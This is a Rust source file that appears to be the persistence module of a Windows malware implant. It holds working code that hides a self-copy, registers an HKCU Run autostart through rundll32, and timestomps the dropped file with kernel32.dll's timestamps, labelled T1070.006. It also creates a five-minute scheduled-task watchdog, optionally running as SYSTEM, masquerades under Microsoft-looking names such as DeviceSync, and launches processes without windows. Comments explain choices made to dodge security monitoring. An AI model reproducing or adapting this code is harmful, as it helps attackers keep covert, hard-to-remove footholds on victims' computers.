// Residency: one hidden copy plus exactly one autostart (HKCU Run).
// Startup .lnk and the scheduled-task watchdog are deliberately gone: both are
// heavily instrumented and the Run key alone covers logon.
use std::path::{Path, PathBuf};
use std::time::Duration;

use windows::core::PCWSTR;
use windows::Win32::Foundation::HMODULE;
use windows::Win32::Foundation::{CloseHandle, FILETIME, HANDLE};
use windows::Win32::Storage::FileSystem::{
    CreateFileW, GetFileInformationByHandle, GetFileTime, GetShortPathNameW, SetFileAttributesW,
    SetFileTime, BY_HANDLE_FILE_INFORMATION, FILE_ATTRIBUTE_HIDDEN, FILE_ATTRIBUTE_NORMAL,
    FILE_READ_ATTRIBUTES, FILE_SHARE_READ, FILE_SHARE_WRITE, FILE_WRITE_ATTRIBUTES, OPEN_EXISTING,
};
use windows::Win32::System::LibraryLoader::{
    GetModuleFileNameW, GetModuleHandleExW, GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS,
    GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT,
};
use windows::Win32::System::Registry::{
    RegCloseKey, RegCreateKeyExW, RegDeleteValueW, RegOpenKeyExW, RegQueryValueExW, RegSetValueExW,
    HKEY, HKEY_CURRENT_USER, KEY_QUERY_VALUE, KEY_SET_VALUE, REG_OPTION_NON_VOLATILE, REG_SZ,
};
use windows::Win32::System::Threading::CreateMutexW;

use crate::net::http::wide;

const RUN_SUB: &str = "Software\\Microsoft\\Windows\\CurrentVersion\\Run";
// pre-rebrand artefacts, removed once
const LEGACY_RUN: &str = "DeviceSync";
const LEGACY_DIR: &str = "Microsoft\\DeviceSync";

pub struct Installed {
    pub path: PathBuf,
    pub copied: bool,
    pub registered: bool,
}

/// Path of our own loaded module (DLL when hosted by rundll32, else the exe).
pub fn module_path() -> PathBuf {
    static ONCE: std::sync::OnceLock<PathBuf> = std::sync::OnceLock::new();
    ONCE.get_or_init(|| unsafe {
        let mut h = HMODULE::default();
        let flags =
            GET_MODULE_HANDLE_EX_FLAG_FROM_ADDRESS | GET_MODULE_HANDLE_EX_FLAG_UNCHANGED_REFCOUNT;
        if GetModuleHandleExW(
            flags,
            PCWSTR(module_path as *const () as *const u16),
            &mut h,
        )
        .is_err()
        {
            return std::env::current_exe().unwrap_or_default();
        }
        let mut buf = [0u16; 1024];
        let n = GetModuleFileNameW(h, &mut buf);
        PathBuf::from(String::from_utf16_lossy(&buf[..n as usize]))
    })
    .clone()
}

pub fn is_dll() -> bool {
    module_path()
        .extension()
        .map(|e| e.eq_ignore_ascii_case("dll"))
        .unwrap_or(false)
}

pub fn target() -> PathBuf {
    crate::os::state::state_dir().join(format!(
        "{}.{}",
        crate::os::config::app(),
        if is_dll() { "dll" } else { "exe" }
    ))
}

/// Prefer a DLL deployed next to the exe over installing the exe itself.
fn dll_sibling() -> Option<PathBuf> {
    let p = module_path().with_file_name(format!("{}.dll", crate::os::config::app()));
    (!is_dll() && p.exists()).then_some(p)
}

/// rundll32 cuts its module argument at the first space and Wine's parser does
/// not honour quotes around the path, so use the 8.3 form when one exists.
/// Quoting alone only saves us on real Windows.
pub(crate) fn host_arg(path: &Path) -> String {
    let s = path.display().to_string();
    if !s.contains(' ') {
        return s;
    }
    let w = wide(&s);
    let n = unsafe { GetShortPathNameW(PCWSTR(w.as_ptr()), None) };
    if n > 0 {
        let mut buf = vec![0u16; n as usize];
        let n = unsafe { GetShortPathNameW(PCWSTR(w.as_ptr()), Some(&mut buf)) };
        if n > 0 && n as usize <= buf.len() {
            return String::from_utf16_lossy(&buf[..n as usize]);
        }
    }
    s
}

/// Same file, even when one side arrives as a long and the other as an 8.3
/// path (rundll32 gets the short form, install() builds the long one). Compares
/// volume serial + file index; Wine's canonicalize keeps short names as-is.
pub(crate) fn same_file(a: &Path, b: &Path) -> bool {
    let id = |p: &Path| -> Option<(u32, u64)> {
        let w = wide(&p.display().to_string());
        let h = unsafe {
            CreateFileW(
                PCWSTR(w.as_ptr()),
                FILE_READ_ATTRIBUTES.0,
                FILE_SHARE_READ | FILE_SHARE_WRITE,
                None,
                OPEN_EXISTING,
                FILE_ATTRIBUTE_NORMAL,
                None,
            )
        }
        .ok()?;
        let mut i = BY_HANDLE_FILE_INFORMATION::default();
        let ok = unsafe { GetFileInformationByHandle(h, &mut i) }.is_ok();
        let _ = unsafe { CloseHandle(h) };
        ok.then_some((
            i.dwVolumeSerialNumber,
            ((i.nFileIndexHigh as u64) << 32) | i.nFileIndexLow as u64,
        ))
    };
    match (id(a), id(b)) {
        (Some(x), Some(y)) => x == y,
        _ => a == b,
    }
}

fn host_cmd(path: &Path) -> String {
    if path
        .extension()
        .map(|e| e.eq_ignore_ascii_case("dll"))
        .unwrap_or(false)
    {
        format!("rundll32.exe \"{}\",Start", host_arg(path))
    } else {
        format!("\"{}\"", host_arg(path))
    }
}

fn create_named(name: &str) -> Option<HANDLE> {
    let w = wide(name);
    unsafe { CreateMutexW(None, true, PCWSTR(w.as_ptr())).ok() }
}

/// Some((handle, already_running)); keep the handle alive to hold the name.
pub fn mutex() -> Option<(HANDLE, bool)> {
    let base = format!("{}-1", crate::os::config::app());
    let h = create_named(&format!("Global\\{base}"))
        .or_else(|| create_named(&format!("Local\\{base}")))?;
    let exists = unsafe { windows_sys::Win32::Foundation::GetLastError() }
        == windows_sys::Win32::Foundation::ERROR_ALREADY_EXISTS;
    Some((h, exists))
}

fn read_run_value(name: &str) -> Option<String> {
    unsafe {
        let sub = wide(RUN_SUB);
        let mut key = HKEY::default();
        if RegOpenKeyExW(
            HKEY_CURRENT_USER,
            PCWSTR(sub.as_ptr()),
            0,
            KEY_QUERY_VALUE,
            &mut key,
        )
        .is_err()
        {
            return None;
        }
        let n = wide(name);
        let mut buf = [0u8; 1024];
        let mut len = buf.len() as u32;
        let mut ty = REG_SZ;
        let got = RegQueryValueExW(
            key,
            PCWSTR(n.as_ptr()),
            None,
            Some(&mut ty),
            Some(buf.as_mut_ptr()),
            Some(&mut len),
        );
        let _ = RegCloseKey(key);
        got.ok()?;
        let units = std::slice::from_raw_parts(
            buf.as_ptr() as *const u16,
            (len as usize / 2).min(buf.len() / 2),
        );
        Some(
            String::from_utf16_lossy(units)
                .trim_end_matches('\0')
                .trim()
                .to_string(),
        )
    }
}

fn set_run_value(name: &str, want: &str) -> bool {
    let want = want.to_string();
    if read_run_value(name).as_deref() == Some(want.as_str()) {
        return true;
    }
    unsafe {
        let sub = wide(RUN_SUB);
        let mut key = HKEY::default();
        if RegCreateKeyExW(
            HKEY_CURRENT_USER,
            PCWSTR(sub.as_ptr()),
            0,
            PCWSTR::null(),
            REG_OPTION_NON_VOLATILE,
            KEY_SET_VALUE,
            None,
            &mut key,
            None,
        )
        .is_err()
        {
            return false;
        }
        let n = wide(name);
        let val = wide(&want);
        let bytes = std::slice::from_raw_parts(val.as_ptr() as *const u8, val.len() * 2);
        let ok = RegSetValueExW(key, PCWSTR(n.as_ptr()), 0, REG_SZ, Some(bytes)).is_ok();
        let _ = RegCloseKey(key);
        ok
    }
}

fn delete_run_value(name: &str) {
    unsafe {
        let sub = wide(RUN_SUB);
        let mut key = HKEY::default();
        if RegCreateKeyExW(
            HKEY_CURRENT_USER,
            PCWSTR(sub.as_ptr()),
            0,
            PCWSTR::null(),
            REG_OPTION_NON_VOLATILE,
            KEY_SET_VALUE,
            None,
            &mut key,
            None,
        )
        .is_ok()
        {
            let n = wide(name);
            let _ = RegDeleteValueW(key, PCWSTR(n.as_ptr()));
            let _ = RegCloseKey(key);
        }
    }
}

/// Give the dropped copy the timestamps of a signed system image (T1070.006).
fn timestomp(target: &Path) {
    unsafe {
        let root = std::env::var("SystemRoot").unwrap_or_else(|_| "C:\\Windows".into());
        let src = wide(&format!("{root}\\System32\\kernel32.dll"));
        let Ok(sh) = CreateFileW(
            PCWSTR(src.as_ptr()),
            FILE_READ_ATTRIBUTES.0,
            FILE_SHARE_READ | FILE_SHARE_WRITE,
            None,
            OPEN_EXISTING,
            FILE_ATTRIBUTE_NORMAL,
            None,
        ) else {
            return;
        };
        let (mut c, mut a, mut w) = (
            FILETIME::default(),
            FILETIME::default(),
            FILETIME::default(),
        );
        if GetFileTime(sh, Some(&mut c), Some(&mut a), Some(&mut w)).is_ok() {
            let t = wide(&target.display().to_string());
            if let Ok(th) = CreateFileW(
                PCWSTR(t.as_ptr()),
                FILE_WRITE_ATTRIBUTES.0,
                FILE_SHARE_READ | FILE_SHARE_WRITE,
                None,
                OPEN_EXISTING,
                FILE_ATTRIBUTE_NORMAL,
                None,
            ) {
                let _ = SetFileTime(th, Some(&c), Some(&a), Some(&w));
                let _ = CloseHandle(th);
            }
        }
        let _ = CloseHandle(sh);
    }
}

fn legacy_cleanup() {
    // Run value, Startup shortcut and task from the Microsoft/DeviceSync era.
    delete_run_value(LEGACY_RUN);
    if let Some(appdata) = std::env::var_os("APPDATA") {
        let old = PathBuf::from(appdata)
            .join("Microsoft\\Windows\\Start Menu\\Programs\\Startup\\DeviceSync.lnk");
        let _ = std::fs::remove_file(old);
    }
    let _ = std::process::Command::new("schtasks")
        .args([
            "/delete",
            "/tn",
            "\\Microsoft\\Windows\\DeviceSync\\Watchdog",
            "/f",
        ])
        .creation_flags_no_window()
        .status();
    if let Some(local) = std::env::var_os("LOCALAPPDATA") {
        let old = PathBuf::from(local).join(LEGACY_DIR);
        let _ = std::fs::remove_file(old.join("DeviceSync.old"));
        let _ = std::fs::remove_file(old.join("wd.ok"));
        let _ = std::fs::remove_file(old.join("DeviceSync.exe"));
        let _ = std::fs::remove_dir(old);
    }
}

trait NoWindow {
    fn creation_flags_no_window(&mut self) -> &mut Self;
}
impl NoWindow for std::process::Command {
    fn creation_flags_no_window(&mut self) -> &mut Self {
        use std::os::windows::process::CommandExt;
        self.creation_flags(0x0800_0000)
    }
}

/// Idempotent, age-aware self-install.
pub fn install() -> Option<Installed> {
    // the *source* decides the target kind: a sibling DLL means we install the
    // DLL (and must run it through rundll32), never copy it to a .exe name
    let sibling = dll_sibling();
    let use_dll = is_dll() || sibling.is_some();
    let t = crate::os::state::state_dir().join(format!(
        "{}.{}",
        crate::os::config::app(),
        if use_dll { "dll" } else { "exe" }
    ));
    if use_dll {
        // drop a stale other-kind image (older builds could install the DLL
        // under the .exe name)
        let stale = t.with_extension("exe");
        if stale != t {
            for ext in [None, Some("old"), Some("bad"), Some("bak")] {
                let p = match ext {
                    Some(e) => stale.with_extension(e),
                    None => stale.clone(),
                };
                let _ = std::fs::remove_file(p);
            }
        }
    }
    let cur = sibling.unwrap_or_else(module_path);
    let mut copied = false;
    if !same_file(&cur, &t) {
        let _ = std::fs::create_dir_all(crate::os::state::state_dir());
        let newer = match (
            std::fs::metadata(&cur).and_then(|m| m.modified()),
            std::fs::metadata(&t).and_then(|m| m.modified()),
        ) {
            (Ok(a), Ok(b)) => a > b + Duration::from_secs(2),
            _ => true,
        };
        if newer {
            if std::fs::copy(&cur, &t).is_err() {
                // the resident image cannot be overwritten in place
                let old = t.with_extension("old");
                let _ = std::fs::remove_file(&old);
                let _ = std::fs::rename(&t, &old);
                if std::fs::copy(&cur, &t).is_err() {
                    return None;
                }
            }
            copied = true;
            timestomp(&t);
        }
    }
    unsafe {
        let w = wide(&t.display().to_string());
        let _ = SetFileAttributesW(PCWSTR(w.as_ptr()), FILE_ATTRIBUTE_HIDDEN);
    }
    let registered = set_run_value(&crate::os::config::runkey(), &host_cmd(&t));
    // the pre-rebrand artefacts only need removing once
    if !crate::os::state::state_dir().join("legacy.ok").exists() {
        legacy_cleanup();
        let _ = std::fs::create_dir_all(crate::os::state::state_dir());
        let _ = std::fs::write(crate::os::state::state_dir().join("legacy.ok"), b"1");
    }
    Some(Installed {
        path: t,
        copied,
        registered,
    })
}

pub fn relaunch(path: &Path, args: &[&str]) -> bool {
    use std::os::windows::process::CommandExt;
    let mut c = if path
        .extension()
        .map(|e| e.eq_ignore_ascii_case("dll"))
        .unwrap_or(false)
    {
        let mut c = std::process::Command::new("rundll32.exe");
        c.arg(format!("{},Start", host_arg(path)));
        c
    } else {
        std::process::Command::new(path)
    };
    c.args(args).creation_flags(0x0800_0000).spawn().is_ok()
}

fn watchdog_name() -> String {
    format!("\\Microsoft\\Windows\\{0}\\{0}", crate::os::config::app())
}

/// Opt-in recovery task. `system` requires elevation and survives logoff, the
/// plain logon task does not.
pub fn watchdog(scope: &str, on: bool) -> bool {
    let name = watchdog_name();
    if on {
        let tr = host_cmd(&target());
        let mut args: Vec<String> = vec![
            "/create".into(),
            "/tn".into(),
            name.clone(),
            "/tr".into(),
            tr,
        ];
        // repeat: a killed host must return without a reboot. Mutex makes the
        // duplicate safe when one instance is already up.
        if scope == "system" {
            args.extend([
                "/sc".into(),
                "minute".into(),
                "/mo".into(),
                "5".into(),
                "/ru".into(),
                "SYSTEM".into(),
                "/rl".into(),
                "highest".into(),
            ]);
        } else {
            args.extend([
                "/sc".into(),
                "minute".into(),
                "/mo".into(),
                "5".into(),
                "/it".into(),
            ]);
        }
        args.push("/f".into());
        let ok = std::process::Command::new("schtasks")
            .args(&args)
            .creation_flags_no_window()
            .status()
            .map(|s| s.success())
            .unwrap_or(false);
        if ok {
            let _ = std::fs::create_dir_all(crate::os::state::state_dir());
            let _ = std::fs::write(crate::os::state::state_dir().join("wd.ok"), b"1");
        }
        ok
    } else {
        let ok = std::process::Command::new("schtasks")
            .args(["/delete", "/tn", &name, "/f"])
            .creation_flags_no_window()
            .status()
            .map(|s| s.success())
            .unwrap_or(false);
        let _ = std::fs::remove_file(crate::os::state::state_dir().join("wd.ok"));
        ok
    }
}

pub fn watchdog_on() -> bool {
    crate::os::state::state_dir().join("wd.ok").exists()
}

pub fn uninstall() {
    if watchdog_on() {
        let _ = watchdog("logon", false);
    }
    delete_run_value(&crate::os::config::runkey());
    let base = crate::os::state::state_dir().join(crate::os::config::app());
    for ext in ["dll", "exe"] {
        let p = base.with_extension(ext);
        for suffix in ["old", "bad", "bak"] {
            let _ = std::fs::remove_file(p.with_extension(suffix));
        }
        let _ = std::fs::remove_file(&p);
        if p.exists() {
            unsafe {
                let w = wide(&p.display().to_string());
                let _ = windows::Win32::Storage::FileSystem::MoveFileExW(
                    PCWSTR(w.as_ptr()),
                    PCWSTR::null(),
                    windows::Win32::Storage::FileSystem::MOVEFILE_DELAY_UNTIL_REBOOT,
                );
            }
        }
    }
    crate::os::state::scrub();
}
